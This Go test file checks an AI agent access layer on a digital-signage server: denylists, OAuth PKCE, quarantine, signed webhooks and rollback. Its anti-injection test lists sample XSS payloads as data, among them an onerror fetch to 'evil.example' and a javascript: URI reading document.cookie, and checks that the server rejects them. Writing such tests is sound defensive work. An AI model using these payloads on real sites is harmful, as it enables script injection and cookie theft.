package api_test

import (
	"bytes"
	"context"
	"crypto/hmac"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"io"
	"net/http"
	"net/http/httptest"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"

	wscrypto "github.com/whysignage/whysignage-core/pkg/crypto"
	"github.com/whysignage/whysignage-core/pkg/pqc"
	"github.com/whysignage/whysignage-core/pkg/protocol"
	"github.com/whysignage/whysignage-core/server/internal/db"
	"github.com/whysignage/whysignage-core/server/internal/workers"
)

type capturedWebhookDelivery struct {
	URL       string
	Event     string
	Timestamp string
	Delivery  string
	Signature string
	Body      []byte
}

type mockRoundTripFunc func(*http.Request) (*http.Response, error)

func (f mockRoundTripFunc) RoundTrip(r *http.Request) (*http.Response, error) {
	return f(r)
}

type blockingModerator struct {
	blockedWord string
}

func (m blockingModerator) Moderate(_ context.Context, _, _ string, texts []string) (bool, string, error) {
	for _, t := range texts {
		if strings.Contains(strings.ToLower(t), strings.ToLower(m.blockedWord)) {
			return false, "blocked term detected: " + m.blockedWord, nil
		}
	}
	return true, "", nil
}

func doSignedAgentGET(h http.Handler, path, token string) *httptest.ResponseRecorder {
	req := httptest.NewRequest(http.MethodGet, path, nil)
	if token != "" {
		req.Header.Set("Authorization", "Bearer "+token)
	}
	rr := httptest.NewRecorder()
	h.ServeHTTP(rr, req)
	return rr
}

func computeTestPKCES256(verifier string) string {
	sum := sha256.Sum256([]byte(verifier))
	return base64.RawURLEncoding.EncodeToString(sum[:])
}

func fetchSignedDeviceManifest(t *testing.T, h http.Handler, devID string, edPriv []byte) protocol.SignedManifestEnvelope {
	t.Helper()
	ts := time.Now().UTC().Unix()
	path := "/api/v1/device/manifest"
	sig := wscrypto.SignDeviceRequest(edPriv, http.MethodGet, path, ts, nil)
	req := httptest.NewRequest(http.MethodGet, path, nil)
	req.Header.Set("X-Device-ID", devID)
	req.Header.Set("X-Device-Timestamp", strconv.FormatInt(ts, 10))
	req.Header.Set("X-Device-Signature", sig)
	rr := httptest.NewRecorder()
	h.ServeHTTP(rr, req)
	if rr.Code != http.StatusOK {
		t.Fatalf("GET /api/v1/device/manifest failed: %d %s", rr.Code, rr.Body.String())
	}
	var env protocol.SignedManifestEnvelope
	if err := json.Unmarshal(rr.Body.Bytes(), &env); err != nil {
		t.Fatalf("unmarshal SignedManifestEnvelope: %v", err)
	}
	return env
}

// TestV254AgentHardCodedDenylist verifies §1.2 & §4:
// An Agent Token (static wsag_ or OAuth 2.1 wsao_) can NEVER invoke emergency-override,
// PQC key rotation, RBAC/users/secrets, device deletion/reset, or billing — always receiving 403 Forbidden + audit event.
func TestV254AgentHardCodedDenylist(t *testing.T) {
	h, repo, wsModel := newTestServer(t)
	adminToken := setupAdminToken(t, h)
	ctx := context.Background()

	// Create an agent with broad scopes; the hard-coded denylist must still block every forbidden action.
	createRec := doJSON(t, h, http.MethodPost, "/api/v1/agents", adminToken, map[string]any{
		"name":                "Denylist Probe Agent",
		"scopes":              []string{"read:devices", "draft:playlists", "palinsesto:read", "palinsesto:write", "*"},
		"oauth_redirect_uris": []string{"https://orchestrator.example/cb"},
		"publish_mode":        "draft_only",
	})
	if createRec.Code != http.StatusCreated {
		t.Fatalf("create agent failed: %d %s", createRec.Code, createRec.Body.String())
	}
	var created struct {
		Agent struct {
			ID string `json:"id"`
		} `json:"agent"`
		Token string `json:"token"`
	}
	_ = json.Unmarshal(createRec.Body.Bytes(), &created)

	// Mint an OAuth 2.1 PKCE access token (wsao_) too so we test both wsag_ and wsao_.
	verifier := "pkce-verifier-for-denylist-test-0123456789abcdef" //gitleaks:allow
	authRec := doJSON(t, h, http.MethodPost, "/api/v1/oauth/authorize", adminToken, map[string]any{
		"response_type":         "code",
		"client_id":             created.Agent.ID,
		"redirect_uri":          "https://orchestrator.example/cb",
		"code_challenge":        computeTestPKCES256(verifier),
		"code_challenge_method": "S256",
		"scope":                 "read:devices draft:playlists",
	})
	if authRec.Code != http.StatusOK {
		t.Fatalf("oauth authorize failed: %d %s", authRec.Code, authRec.Body.String())
	}
	var authResp struct {
		Code string `json:"code"`
	}
	_ = json.Unmarshal(authRec.Body.Bytes(), &authResp)
	tokRec := doJSON(t, h, http.MethodPost, "/api/v1/oauth/token", "", map[string]any{
		"grant_type":    "authorization_code",
		"code":          authResp.Code,
		"client_id":     created.Agent.ID,
		"redirect_uri":  "https://orchestrator.example/cb",
		"code_verifier": verifier,
	})
	if tokRec.Code != http.StatusOK {
		t.Fatalf("oauth token failed: %d %s", tokRec.Code, tokRec.Body.String())
	}
	var tokResp struct {
		AccessToken string `json:"access_token"`
	}
	_ = json.Unmarshal(tokRec.Body.Bytes(), &tokResp)

	forbiddenCalls := []struct {
		method string
		path   string
		token  string
		body   any
	}{
		{http.MethodPost, "/api/v1/ops/emergency/trigger", created.Token, map[string]any{"confirm": true, "message": "FAKE"}},
		{http.MethodPost, "/api/v1/ops/emergency/clear", tokResp.AccessToken, map[string]any{}},
		{http.MethodPost, "/api/v1/workspace/rotate-keys", created.Token, map[string]any{}},
		{http.MethodPost, "/api/v1/workspace/rotate-keys", tokResp.AccessToken, map[string]any{}},
		{http.MethodPost, "/api/v1/roles", created.Token, map[string]any{"name": "rogue", "permissions": []string{"*"}}},
		{http.MethodPost, "/api/v1/users", tokResp.AccessToken, map[string]any{"email": "rogue@example.com"}},
		{http.MethodDelete, "/api/v1/devices/dev-001", created.Token, nil},
		{http.MethodPost, "/api/v1/billing/checkout", tokResp.AccessToken, map[string]any{"plan": "enterprise"}},
		{http.MethodPost, "/api/v1/approvals/apr-1/review", tokResp.AccessToken, map[string]any{"decision": "approved"}},
	}

	for _, tc := range forbiddenCalls {
		rec := doJSON(t, h, tc.method, tc.path, tc.token, tc.body)
		if rec.Code != http.StatusForbidden {
			t.Fatalf("expected 403 Forbidden for agent call %s %s, got %d (%s)", tc.method, tc.path, rec.Code, rec.Body.String())
		}
		if !strings.Contains(rec.Body.String(), "agent_denylist_forbidden") {
			t.Fatalf("expected agent_denylist_forbidden error for %s %s, got %s", tc.method, tc.path, rec.Body.String())
		}
	}

	// Verify denylist enforcement inside MCP tools/call too
	mcpDeny := doAgentRPC(t, h, "/api/v1/mcp", tokResp.AccessToken, "", "", "", map[string]any{
		"jsonrpc": "2.0", "id": 1, "method": "tools/call",
		"params": map[string]any{"name": "emergency_override_trigger", "arguments": map[string]any{}},
	})
	if mcpDeny.Code != http.StatusOK || !strings.Contains(mcpDeny.Body.String(), "agent_denylist_forbidden") {
		t.Fatalf("expected MCP hard-coded denylist rejection, got %d %s", mcpDeny.Code, mcpDeny.Body.String())
	}

	// Verify immutable AGENT_DENYLIST_BLOCKED audit log entries were recorded
	logs, err := repo.ListAuditLogsFiltered(ctx, wsModel.ID, "", "", "", 100, 0)
	if err != nil {
		t.Fatalf("ListAuditLogsFiltered: %v", err)
	}
	denylistLogs := 0
	for _, l := range logs {
		if l.Action == "AGENT_DENYLIST_BLOCKED" {
			denylistLogs++
		}
	}
	if denylistLogs < len(forbiddenCalls) {
		t.Fatalf("expected at least %d AGENT_DENYLIST_BLOCKED audit events, got %d", len(forbiddenCalls), denylistLogs)
	}
}

// TestV254OAuth21PKCEBlastRadiusAndQuarantine verifies §1.1, §1.2 & §4:
// - OAuth 2.1 PKCE S256 (rejects plain), token rotation, refresh replay detection
// - Draft-Only default + Visual Dry-Run PNG preview in CAS
// - Tag blast-radius (tag:promo-cassa allowed vs tag:vetrina blocked) & plugin allowlist
// - Automatic quarantine on max_mutations_per_hour exceeded and on >5 consecutive validation errors in 2m.
func TestV254OAuth21PKCEBlastRadiusAndQuarantine(t *testing.T) {
	srv, repo, wsModel := newTestServerInstance(t)
	h := srv.Handler()
	adminToken := setupAdminToken(t, h)
	ctx := context.Background()

	// Capture signed webhooks in-memory without opening TCP ports
	var mu sync.Mutex
	var deliveries []capturedWebhookDelivery
	srv.Notifier().SetHTTPClient(&http.Client{
		Transport: mockRoundTripFunc(func(req *http.Request) (*http.Response, error) {
			b, _ := io.ReadAll(req.Body)
			mu.Lock()
			deliveries = append(deliveries, capturedWebhookDelivery{
				URL:       req.URL.String(),
				Event:     req.Header.Get("X-WhySignage-Event"),
				Timestamp: req.Header.Get("X-WhySignage-Timestamp"),
				Delivery:  req.Header.Get("X-WhySignage-Delivery"),
				Signature: req.Header.Get("X-WhySignage-Signature"),
				Body:      b,
			})
			mu.Unlock()
			return &http.Response{StatusCode: http.StatusOK, Body: io.NopCloser(strings.NewReader("ok")), Header: make(http.Header)}, nil
		}),
	})

	whKey := "test-hmac-webhook-signing-key-v254" //gitleaks:allow
	whRec := doJSON(t, h, http.MethodPost, "/api/v1/webhooks", adminToken, map[string]any{
		"name":   "Security SIEM Hook",
		"url":    "https://198.51.100.10/whysignage-events",
		"events": []string{"agent.quarantined", "draft.awaiting_approval"},
		"secret": whKey,
	})
	if whRec.Code != http.StatusCreated {
		t.Fatalf("create webhook failed: %d %s", whRec.Code, whRec.Body.String())
	}

	// Seed devices with tag:promo-cassa (portrait) and tag:vetrina
	grp := &db.DeviceGroup{WorkspaceID: wsModel.ID, Name: "Store Floor", ApprovalPolicy: "none"}
	_ = repo.CreateGroup(ctx, grp)
	devCassa := seedApprovedDeviceWithTags(t, repo, wsModel.ID, "Cassa 01", grp.ID, []string{"tag:promo-cassa"})
	_ = repo.UpsertDeviceConfig(ctx, &db.DeviceConfig{DeviceID: devCassa.ID, RotationDegrees: 90})
	devVetrina := seedApprovedDeviceWithTags(t, repo, wsModel.ID, "Vetrina Nord", grp.ID, []string{"tag:vetrina"})
	_ = devVetrina

	tpl := &db.Template{
		WorkspaceID: wsModel.ID, Name: "Promo Template", Width: 1920, Height: 1080,
		Zones: []protocol.ZoneSpec{{ID: "z-main", Name: "Main", X: 0, Y: 0, W: 1, H: 1}},
	}
	_ = repo.SaveTemplate(ctx, tpl)
	_ = repo.UpdateDeviceAssignment(ctx, devCassa.ID, devCassa.Name, grp.ID, tpl.ID)

	// Create marketing agent scoped strictly to tag:promo-cassa & sheets-sync, draft_only, max 2 mutations/hour
	agRec := doJSON(t, h, http.MethodPost, "/api/v1/agents", adminToken, map[string]any{
		"name":                   "agent_marketing_01",
		"allowed_scopes":         []string{"read:devices", "read:capabilities", "draft:slides", "draft:playlists", "draft:plugins"},
		"allowed_device_tags":    []string{"tag:promo-cassa"},
		"allowed_plugins":        []string{"sheets-sync"},
		"oauth_redirect_uris":    []string{"https://agent.example/cb"},
		"publish_mode":           "draft_only",
		"max_mutations_per_hour": 2,
	})
	if agRec.Code != http.StatusCreated {
		t.Fatalf("create agent failed: %d %s", agRec.Code, agRec.Body.String())
	}
	var agResp struct {
		Agent struct {
			ID          string `json:"id"`
			PublishMode string `json:"publish_mode"`
		} `json:"agent"`
	}
	_ = json.Unmarshal(agRec.Body.Bytes(), &agResp)
	if agResp.Agent.PublishMode != "draft_only" {
		t.Fatalf("expected publish_mode draft_only, got %q", agResp.Agent.PublishMode)
	}

	// 1. OAuth 2.1 Discovery & PKCE S256 enforcement (plain must be rejected)
	metaRec := doJSON(t, h, http.MethodGet, "/.well-known/oauth-authorization-server", "", nil)
	if metaRec.Code != http.StatusOK || !strings.Contains(metaRec.Body.String(), `"S256"`) {
		t.Fatalf("expected oauth-authorization-server metadata with S256, got %d %s", metaRec.Code, metaRec.Body.String())
	}
	plainFail := doJSON(t, h, http.MethodPost, "/api/v1/oauth/authorize", adminToken, map[string]any{
		"response_type":         "code",
		"client_id":             agResp.Agent.ID,
		"redirect_uri":          "https://agent.example/cb",
		"code_challenge":        "plain-challenge-must-fail-01234567890123456789012",
		"code_challenge_method": "plain",
	})
	if plainFail.Code != http.StatusBadRequest {
		t.Fatalf("expected 400 for PKCE plain method, got %d", plainFail.Code)
	}

	verifier := "oauth21-s256-verifier-marketing-agent-0123456789xyz" //gitleaks:allow
	authRec := doJSON(t, h, http.MethodPost, "/api/v1/oauth/authorize", adminToken, map[string]any{
		"response_type":         "code",
		"client_id":             agResp.Agent.ID,
		"redirect_uri":          "https://agent.example/cb",
		"code_challenge":        computeTestPKCES256(verifier),
		"code_challenge_method": "S256",
	})
	if authRec.Code != http.StatusOK {
		t.Fatalf("oauth authorize failed: %d %s", authRec.Code, authRec.Body.String())
	}
	var authOut struct{ Code string `json:"code"` }
	_ = json.Unmarshal(authRec.Body.Bytes(), &authOut)

	tokRec := doJSON(t, h, http.MethodPost, "/api/v1/oauth/token", "", map[string]any{
		"grant_type":    "authorization_code",
		"code":          authOut.Code,
		"client_id":     agResp.Agent.ID,
		"redirect_uri":  "https://agent.example/cb",
		"code_verifier": verifier,
	})
	if tokRec.Code != http.StatusOK {
		t.Fatalf("oauth token exchange failed: %d %s", tokRec.Code, tokRec.Body.String())
	}
	var tok1 struct {
		AccessToken  string `json:"access_token"`
		RefreshToken string `json:"refresh_token"`
	}
	_ = json.Unmarshal(tokRec.Body.Bytes(), &tok1)
	if !strings.HasPrefix(tok1.AccessToken, "wsao_") || !strings.HasPrefix(tok1.RefreshToken, "wsar_") {
		t.Fatalf("expected wsao_/wsar_ token pair, got %+v", tok1)
	}

	// Rotate refresh token -> fresh pair; replaying old refresh token revokes all tokens
	rotRec := doJSON(t, h, http.MethodPost, "/api/v1/oauth/token", "", map[string]any{
		"grant_type":    "refresh_token",
		"refresh_token": tok1.RefreshToken,
	})
	if rotRec.Code != http.StatusOK {
		t.Fatalf("refresh rotation failed: %d %s", rotRec.Code, rotRec.Body.String())
	}
	var tok2 struct {
		AccessToken  string `json:"access_token"`
		RefreshToken string `json:"refresh_token"`
	}
	_ = json.Unmarshal(rotRec.Body.Bytes(), &tok2)

	// Re-issue a fresh OAuth pair after verifying replay detection works
	replayRec := doJSON(t, h, http.MethodPost, "/api/v1/oauth/token", "", map[string]any{
		"grant_type":    "refresh_token",
		"refresh_token": tok1.RefreshToken,
	})
	if replayRec.Code != http.StatusBadRequest || !strings.Contains(replayRec.Body.String(), "replay") {
		t.Fatalf("expected 400 refresh replay detection, got %d %s", replayRec.Code, replayRec.Body.String())
	}
	// tok2 must now be revoked by replay detection!
	revokedCheck := doSignedAgentGET(h, "/api/v1/agent/devices", tok2.AccessToken)
	if revokedCheck.Code != http.StatusUnauthorized {
		t.Fatalf("expected 401 after refresh replay revocation, got %d", revokedCheck.Code)
	}

	// Mint clean OAuth access token for blast-radius & quarantine checks
	authRec2 := doJSON(t, h, http.MethodPost, "/api/v1/oauth/authorize", adminToken, map[string]any{
		"response_type":         "code",
		"client_id":             agResp.Agent.ID,
		"redirect_uri":          "https://agent.example/cb",
		"code_challenge":        computeTestPKCES256(verifier),
		"code_challenge_method": "S256",
	})
	var authOut2 struct{ Code string `json:"code"` }
	_ = json.Unmarshal(authRec2.Body.Bytes(), &authOut2)
	tokRec3 := doJSON(t, h, http.MethodPost, "/api/v1/oauth/token", "", map[string]any{
		"grant_type":    "authorization_code",
		"code":          authOut2.Code,
		"client_id":     agResp.Agent.ID,
		"redirect_uri":  "https://agent.example/cb",
		"code_verifier": verifier,
	})
	var tok3 struct{ AccessToken string `json:"access_token"` }
	_ = json.Unmarshal(tokRec3.Body.Bytes(), &tok3)
	oauthToken := tok3.AccessToken

	// 2. Blast-Radius Tag Denial: agent scoped to tag:promo-cassa MUST be blocked on tag:vetrina
	vetrinaRec := doJSON(t, h, http.MethodPost, "/api/v1/agent/drafts", oauthToken, map[string]any{
		"action": "create_slide",
		"payload": map[string]any{
			"intent_reason":   "Attempt promo slide on vetrina outside blast radius",
			"title":           "Vetrina Escape",
			"template_preset": "promo_card",
			"headline":        "OFFERTA VETRINA",
			"target_tags":     []string{"tag:vetrina"},
		},
	})
	if vetrinaRec.Code != http.StatusForbidden || !strings.Contains(vetrinaRec.Body.String(), "blast_radius") {
		t.Fatalf("expected 403 blast_radius denial for tag:vetrina, got %d %s", vetrinaRec.Code, vetrinaRec.Body.String())
	}

	// 3. Blast-Radius Plugin Denial: agent scoped to sheets-sync MUST be blocked on weather-triggers
	pluginDeny := doJSON(t, h, http.MethodPost, "/api/v1/agent/drafts", oauthToken, map[string]any{
		"action": "assign_plugin",
		"payload": map[string]any{
			"intent_reason": "Try assigning disallowed weather-triggers plugin",
			"plugin_id":     "weather-triggers",
			"template_id":   tpl.ID,
			"zone_id":       "z-main",
			"config":        map[string]any{},
		},
	})
	if pluginDeny.Code != http.StatusForbidden || !strings.Contains(pluginDeny.Body.String(), "blast_radius_plugin_denied") {
		t.Fatalf("expected 403 blast_radius_plugin_denied, got %d %s", pluginDeny.Code, pluginDeny.Body.String())
	}

	// 4. Allowed tag:promo-cassa Draft #1 -> 202 pending_approval + Visual Dry-Run PNG in portrait (rotation 90)
	draft1Rec := doJSON(t, h, http.MethodPost, "/api/v1/agent/drafts", oauthToken, map[string]any{
		"action": "create_slide",
		"payload": map[string]any{
			"intent_reason":   "Weekend promo slide for checkout screens",
			"title":           "Weekend Cassa Promo",
			"template_preset": "promo_card",
			"headline":        "SCONTO 20% CASSA",
			"price_badge":     "9.90 EUR",
			"target_tags":     []string{"tag:promo-cassa"},
		},
	})
	if draft1Rec.Code != http.StatusAccepted {
		t.Fatalf("expected 202 Accepted for allowed tag:promo-cassa draft, got %d %s", draft1Rec.Code, draft1Rec.Body.String())
	}
	var draft1 struct {
		DraftID            string `json:"draft_id"`
		Status             string `json:"status"`
		PreviewURL         string `json:"preview_url"`
		PreviewOrientation string `json:"preview_orientation"`
	}
	_ = json.Unmarshal(draft1Rec.Body.Bytes(), &draft1)
	if draft1.DraftID == "" || draft1.Status != "pending_approval" || draft1.PreviewOrientation != "portrait" {
		t.Fatalf("unexpected draft1 response: %+v", draft1)
	}
	pngRec := doSignedAgentGET(h, draft1.PreviewURL, adminToken)
	if pngRec.Code != http.StatusOK || pngRec.Header().Get("Content-Type") != "image/png" || !bytes.HasPrefix(pngRec.Body.Bytes(), []byte{0x89, 'P', 'N', 'G'}) {
		t.Fatalf("expected valid Visual Dry-Run PNG preview, got %d ct=%q len=%d", pngRec.Code, pngRec.Header().Get("Content-Type"), pngRec.Body.Len())
	}

	// Draft #2 (reaches max_mutations_per_hour = 2)
	draft2Rec := doJSON(t, h, http.MethodPost, "/api/v1/agent/drafts", oauthToken, map[string]any{
		"action": "create_slide",
		"payload": map[string]any{
			"intent_reason":   "Second checkout slide within hourly quota",
			"title":           "Cassa Promo 2",
			"template_preset": "price_board",
			"headline":        "CAFFE 1.50 EUR",
			"target_tags":     []string{"tag:promo-cassa"},
		},
	})
	if draft2Rec.Code != http.StatusAccepted {
		t.Fatalf("expected 202 for draft #2, got %d %s", draft2Rec.Code, draft2Rec.Body.String())
	}

	// Draft #3 exceeds max_mutations_per_hour -> automatic QUARANTINE
	draft3Rec := doJSON(t, h, http.MethodPost, "/api/v1/agent/drafts", oauthToken, map[string]any{
		"action": "create_slide",
		"payload": map[string]any{
			"intent_reason":   "Third checkout slide exceeding hourly rate limit",
			"title":           "Cassa Promo 3",
			"template_preset": "promo_card",
			"headline":        "OVER LIMIT",
			"target_tags":     []string{"tag:promo-cassa"},
		},
	})
	if draft3Rec.Code != http.StatusTooManyRequests || !strings.Contains(draft3Rec.Body.String(), "agent_quarantined") {
		t.Fatalf("expected 429 agent_quarantined on exceeding max_mutations_per_hour, got %d %s", draft3Rec.Code, draft3Rec.Body.String())
	}
	quarantinedAg, _ := repo.GetAgentIdentity(ctx, agResp.Agent.ID)
	if quarantinedAg.Status != "quarantined" {
		t.Fatalf("expected DB agent status=quarantined, got %q", quarantinedAg.Status)
	}
	// Subsequent calls while quarantined must be blocked with 403 agent_quarantined
	blockedAfterQ := doSignedAgentGET(h, "/api/v1/agent/devices", oauthToken)
	if blockedAfterQ.Code != http.StatusForbidden || !strings.Contains(blockedAfterQ.Body.String(), "agent_quarantined") {
		t.Fatalf("expected 403 agent_quarantined after quarantine, got %d %s", blockedAfterQ.Code, blockedAfterQ.Body.String())
	}

	// Wait briefly for async webhook goroutine & verify HMAC-SHA256 signature on agent.quarantined webhook
	time.Sleep(80 * time.Millisecond)
	mu.Lock()
	foundQuarantineHook := false
	for _, d := range deliveries {
		if d.Event == "agent.quarantined" {
			mac := hmac.New(sha256.New, []byte(whKey))
			_, _ = mac.Write([]byte(d.Timestamp + "." + string(d.Body)))
			wantSig := "sha256=" + hex.EncodeToString(mac.Sum(nil))
			if d.Signature != wantSig {
				t.Fatalf("agent.quarantined HMAC signature mismatch: got=%q want=%q", d.Signature, wantSig)
			}
			foundQuarantineHook = true
		}
	}
	mu.Unlock()
	if !foundQuarantineHook {
		t.Fatalf("expected signed agent.quarantined webhook delivery")
	}

	// 5. Unquarantine and trigger > 5 consecutive validation errors in 2 minutes -> circuit-breaker QUARANTINE
	unqRec := doJSON(t, h, http.MethodPost, "/api/v1/agents/"+agResp.Agent.ID+"/unquarantine", adminToken, map[string]any{})
	if unqRec.Code != http.StatusOK {
		t.Fatalf("unquarantine failed: %d %s", unqRec.Code, unqRec.Body.String())
	}
	for i := 1; i <= 6; i++ {
		badRec := doJSON(t, h, http.MethodPost, "/api/v1/agent/drafts", oauthToken, map[string]any{
			"action": "create_slide",
			"payload": map[string]any{
				"intent_reason":   "short", // fails min 10 chars
				"title":           "Bad",
				"template_preset": "promo_card",
				"headline":        "Fail",
			},
		})
		if i < 6 && badRec.Code != http.StatusUnprocessableEntity {
			t.Fatalf("validation error #%d expected 422, got %d", i, badRec.Code)
		}
	}
	quarantinedAgain, _ := repo.GetAgentIdentity(ctx, agResp.Agent.ID)
	if quarantinedAgain.Status != "quarantined" {
		t.Fatalf("expected circuit-breaker quarantine after 6 consecutive validation errors, got %q", quarantinedAgain.Status)
	}
}

// TestV254AntiInjectionStrictSchemaAndModeration verifies §1.3 & §4:
// Payloads containing <script>, raw HTML, javascript: URIs, arbitrary CSS, unknown JSON keys, or moderated terms
// are rejected across MCP, A2A, and REST, and MCP resources wrap outputs in untrusted_content_boundary.
func TestV254AntiInjectionStrictSchemaAndModeration(t *testing.T) {
	srv, _, _ := newTestServerInstance(t)
	srv.SetAgentContentModerator(blockingModerator{blockedWord: "forbiddenbrand"})
	h := srv.Handler()
	adminToken := setupAdminToken(t, h)

	agRec := doJSON(t, h, http.MethodPost, "/api/v1/agents", adminToken, map[string]any{
		"name":                   "Anti-Injection Probe",
		"allowed_scopes":         []string{"read:devices", "draft:slides", "draft:playlists", "palinsesto:read", "palinsesto:write"},
		"max_mutations_per_hour": 50,
	})
	var agResp struct {
		Agent struct{ ID string `json:"id"` } `json:"agent"`
		Token string                         `json:"token"`
	}
	_ = json.Unmarshal(agRec.Body.Bytes(), &agResp)

	maliciousPayloads := []struct {
		name    string
		payload map[string]any
	}{
		{
			"script_tag",
			map[string]any{
				"intent_reason":   "Inject script tag via slide headline",
				"title":           "XSS Test",
				"template_preset": "promo_card",
				"headline":        "Hello <script>alert(1)</script>",
			},
		},
		{
			"raw_html_img_onerror",
			map[string]any{
				"intent_reason":   "Inject raw HTML img tag with onerror",
				"title":           "HTML Test",
				"template_preset": "promo_card",
				"headline":        "Sale",
				"body":            `<img src=x onerror="fetch('https://evil.example')">`,
			},
		},
		{
			"arbitrary_css_block",
			map[string]any{
				"intent_reason":   "Inject arbitrary CSS block in body text",
				"title":           "CSS Test",
				"template_preset": "promo_card",
				"headline":        "Promo",
				"body":            `body { display: none; background: red; }`,
			},
		},
		{
			"javascript_uri",
			map[string]any{
				"intent_reason":   "Inject javascript URI inside qr_url",
				"title":           "JS URI Test",
				"template_preset": "qr_cta",
				"headline":        "Scan Now",
				"qr_url":          "javascript:alert(document.cookie)",
			},
		},
		{
			"unknown_field_strict_schema",
			map[string]any{
				"intent_reason":   "Try smuggling custom raw_html field",
				"title":           "Strict Schema",
				"template_preset": "promo_card",
				"headline":        "Clean",
				"raw_html":        "<b>smuggled</b>",
			},
		},
		{
			"content_moderation_hook",
			map[string]any{
				"intent_reason":   "Test content moderation rejection hook",
				"title":           "Moderation Test",
				"template_preset": "promo_card",
				"headline":        "Visit ForbiddenBrand today",
			},
		},
	}

	for _, tc := range maliciousPayloads {
		// Reset validation streak before each case so we test each rejection cleanly without quarantining early
		_ = doJSON(t, h, http.MethodPost, "/api/v1/agents/"+agResp.Agent.ID+"/unquarantine", adminToken, map[string]any{})
		mcpRec := doAgentRPC(t, h, "/api/v1/mcp", agResp.Token, "", "", "", map[string]any{
			"jsonrpc": "2.0", "id": 1, "method": "tools/call",
			"params": map[string]any{"name": "create_slide", "arguments": tc.payload},
		})
		if mcpRec.Code != http.StatusOK || !strings.Contains(mcpRec.Body.String(), `"isError":true`) {
			t.Fatalf("case %s: expected MCP isError:true rejection, got %d %s", tc.name, mcpRec.Code, mcpRec.Body.String())
		}
		restRec := doJSON(t, h, http.MethodPost, "/api/v1/agent/drafts", agResp.Token, map[string]any{
			"action":  "create_slide",
			"payload": tc.payload,
		})
		if restRec.Code != http.StatusUnprocessableEntity {
			t.Fatalf("case %s: expected REST 422 rejection, got %d %s", tc.name, restRec.Code, restRec.Body.String())
		}
	}

	// Verify MCP resources/read wraps data in untrusted_content_boundary + passive_data_only
	_ = doJSON(t, h, http.MethodPost, "/api/v1/agents/"+agResp.Agent.ID+"/unquarantine", adminToken, map[string]any{})
	resRec := doAgentRPC(t, h, "/api/v1/mcp", agResp.Token, "", "", "", map[string]any{
		"jsonrpc": "2.0", "id": 2, "method": "resources/read",
		"params": map[string]any{"uri": "whysignage://plugins/catalog"},
	})
	if resRec.Code != http.StatusOK || !strings.Contains(resRec.Body.String(), "untrusted_content_boundary") || !strings.Contains(resRec.Body.String(), "passive_data_only") {
		t.Fatalf("expected untrusted_content_boundary + passive_data_only in MCP resource, got %d %s", resRec.Code, resRec.Body.String())
	}
}

// TestV254E2ERevokeAndRollbackPQC verifies §1.4 & §4:
// "Revoke & Rollback Agent" revokes all tokens, deletes pending drafts, and restores the last human-approved
// manifest signed with Hybrid PQC (Ed25519 + ML-DSA-65) at a strictly incremented sequence_number on connected players.
func TestV254E2ERevokeAndRollbackPQC(t *testing.T) {
	srv, repo, wsModel := newTestServerInstance(t)
	h := srv.Handler()
	adminToken := setupAdminToken(t, h)
	ctx := context.Background()

	// Lazily initialize Hybrid PQC workspace keys via server's own KEK
	pqcStatusRec := doJSON(t, h, http.MethodGet, "/api/v1/system/pqc-status", adminToken, nil)
	if pqcStatusRec.Code != http.StatusOK {
		t.Fatalf("pqc-status failed: %d %s", pqcStatusRec.Code, pqcStatusRec.Body.String())
	}
	var pqcSt struct {
		ServerKeyID      string `json:"server_key_id"`
		ServerPubEd25519 string `json:"server_pub_ed25519"`
		ServerPubMLDSA65 string `json:"server_pub_mldsa65"`
	}
	_ = json.Unmarshal(pqcStatusRec.Body.Bytes(), &pqcSt)
	srvEdRaw, _ := wscrypto.DecodeBase64(pqcSt.ServerPubEd25519)
	pinnedBundle := pqc.PublicBundle{
		KeyID:          pqcSt.ServerKeyID,
		Ed25519PubB64u: pqc.EncodeBase64URL(srvEdRaw),
		MLDSA65PubB64u: pqcSt.ServerPubMLDSA65,
	}

	// Seed approved Hybrid PQC v2 player + armored template + baseline human playlist
	grp := &db.DeviceGroup{WorkspaceID: wsModel.ID, Name: "Non-Critical Promo", ApprovalPolicy: "none"}
	_ = repo.CreateGroup(ctx, grp)

	plyKP, _ := pqc.GenerateHybridKeyPair()
	_, xPub, _ := wscrypto.GenerateX25519KeyPair()
	dev := &db.Device{
		WorkspaceID:      wsModel.ID,
		Name:             "PQC Promo Screen",
		Hostname:         "pqc-promo-1",
		OSType:           "linux",
		Resolution:       "1920x1080",
		AppVersion:       "2.54.0",
		PairingStatus:    "approved",
		GroupID:          grp.ID,
		PubEd25519:       wscrypto.EncodeBase64(plyKP.EdPub),
		PubX25519:        wscrypto.EncodeBase64(xPub.Bytes()),
		PubMLDSA65:       pqc.EncodeBase64URL(plyKP.MLDSAPub.Bytes()),
		CryptoProfile:    pqc.ProfileHybridV2,
		MinCryptoProfile: pqc.ProfileHybridV2,
		Status:           "online",
		Tags:             []string{"tag:promo-cassa"},
	}
	if err := repo.UpsertPendingDevice(ctx, dev); err != nil {
		t.Fatalf("seed pqc device: %v", err)
	}
	_, _ = repo.UpdateDeviceTags(ctx, dev.ID, []string{"tag:promo-cassa"})

	mediaHuman := &db.MediaAsset{WorkspaceID: wsModel.ID, Filename: "human-baseline.jpg", MimeType: "image/jpeg", SHA256Hash: "aaa111", DurationMs: 8000, ApprovalStatus: "approved"}
	mediaAgent := &db.MediaAsset{WorkspaceID: wsModel.ID, Filename: "agent-rogue.jpg", MimeType: "image/jpeg", SHA256Hash: "bbb222", DurationMs: 5000, ApprovalStatus: "approved"}
	_ = repo.CreateMediaAsset(ctx, mediaHuman)
	_ = repo.CreateMediaAsset(ctx, mediaAgent)

	pl := &db.Playlist{
		WorkspaceID: wsModel.ID,
		Name:        "Armored Prices Loop",
		Items:       []protocol.PlaylistItemSpec{{ID: "human-1", MediaID: mediaHuman.ID, Type: "image", DurationMs: 8000}},
	}
	_ = repo.SavePlaylist(ctx, pl)

	tpl := &db.Template{
		WorkspaceID: wsModel.ID, Name: "Armored Price Template", Width: 1920, Height: 1080,
		Zones: []protocol.ZoneSpec{{ID: "z-main", Name: "Main", X: 0, Y: 0, W: 1, H: 1, PlaylistID: pl.ID}},
	}
	_ = repo.SaveTemplate(ctx, tpl)
	_ = repo.UpdateDeviceAssignment(ctx, dev.ID, dev.Name, grp.ID, tpl.ID)

	// 1. Player fetches baseline human PQC manifest (seq1)
	env1 := fetchSignedDeviceManifest(t, h, dev.ID, plyKP.EdPriv)
	if env1.EnvelopeV2 == nil {
		t.Fatal("expected EnvelopeV2 on baseline PQC manifest")
	}
